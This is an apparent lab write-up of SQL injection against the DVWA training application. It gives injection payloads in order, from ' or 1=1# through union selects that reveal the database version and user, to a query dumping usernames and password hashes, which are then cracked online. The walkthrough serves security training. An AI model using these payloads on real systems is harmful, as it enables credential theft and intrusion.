### Summary: Demonstrate how to test for SQL injection vulnerabilities

1. Go to SQL Injection 

![image](https://user-images.githubusercontent.com/113212665/218342976-b58bb2de-589c-4a25-b94f-a7763a906b4d.png)

### **Basic Injection**

_In order to exploit SQL injection vulnerabilities, we need to figure out how the query is built in order to inject our parameter in a situation that the query will remain true._

* Input a 1 into the User ID box

![image](https://user-images.githubusercontent.com/113212665/218343031-4ef0ffab-718f-4b94-b6a8-a0bf0ce68df4.png)

_ This means that this command is being executed in the database **SELECT First_Name,Surname FROM table WHERE**_ 

### **Testing for SQL Injection Vulnerabilities**

2. Test code **'=>** and **1=1#**

![image](https://user-images.githubusercontent.com/113212665/218343219-68156772-9a83-4f98-971b-fc8034c4867c.png)

* code '=> gives me a fatal error 


![image](https://user-images.githubusercontent.com/113212665/218343427-a9c079d7-33a4-45ef-ab65-831288339380.png)

3. Test code ' or 1=1# (when I did the code ' or 1=1# => it returned the same thing) 

![image](https://user-images.githubusercontent.com/113212665/218343542-be84e42e-9557-4af8-b3ca-a1c4dce4f76c.png)

4. Test code ** ' or 0=0 union select null, version() #**

![image](https://user-images.githubusercontent.com/113212665/218343621-28868cf0-fc1a-4dce-9074-5ed8117cf1d4.png)

_ at the the end you can see the database version running the DVWA_ 

5. Test code ** ' or 0=0 union select null, user() #**

![image](https://user-images.githubusercontent.com/113212665/218343703-c8cbc1e2-49a0-4885-ac3d-23176a1c43d8.png)

_shows the account that the DVWA database is run on_ 

6. Test code ** ' and 1=0 union select null, concat(first_name,0x0a,last_name,0x0a,user,0x0a,password) from users #**

![image](https://user-images.githubusercontent.com/113212665/218343744-4bf3c8d6-42ba-4105-a9de-e0e7c6b01a80.png)

_shows usernames and password hashes in the database_ 

7. Open [Password Cracker ](https://crackstation.net/) and decrypt the hashed passwords in the database 

**User: Admin**

![image](https://user-images.githubusercontent.com/113212665/218343909-5466fcd9-6e88-4b02-8da7-1c3d388cfcfd.png)

**User: Gordan Brown**

![image](https://user-images.githubusercontent.com/113212665/218343934-e93e2efc-3cd7-4f08-b70c-c86c603fbd86.png)

**User: Hack Me** 

![image](https://user-images.githubusercontent.com/113212665/218343968-2513a6b8-c3f5-47df-8b24-5422bc3ee886.png)

**User: Pablo Picasso** 

![image](https://user-images.githubusercontent.com/113212665/218343988-0b729c53-3185-4c3f-8094-a8132b03a020.png)

**User: Bob Smith** 

![image](https://user-images.githubusercontent.com/113212665/218344010-3412df50-5b07-48d6-b0a6-f52c6ca7f2ed.png)


_Hashes are all md5_ 






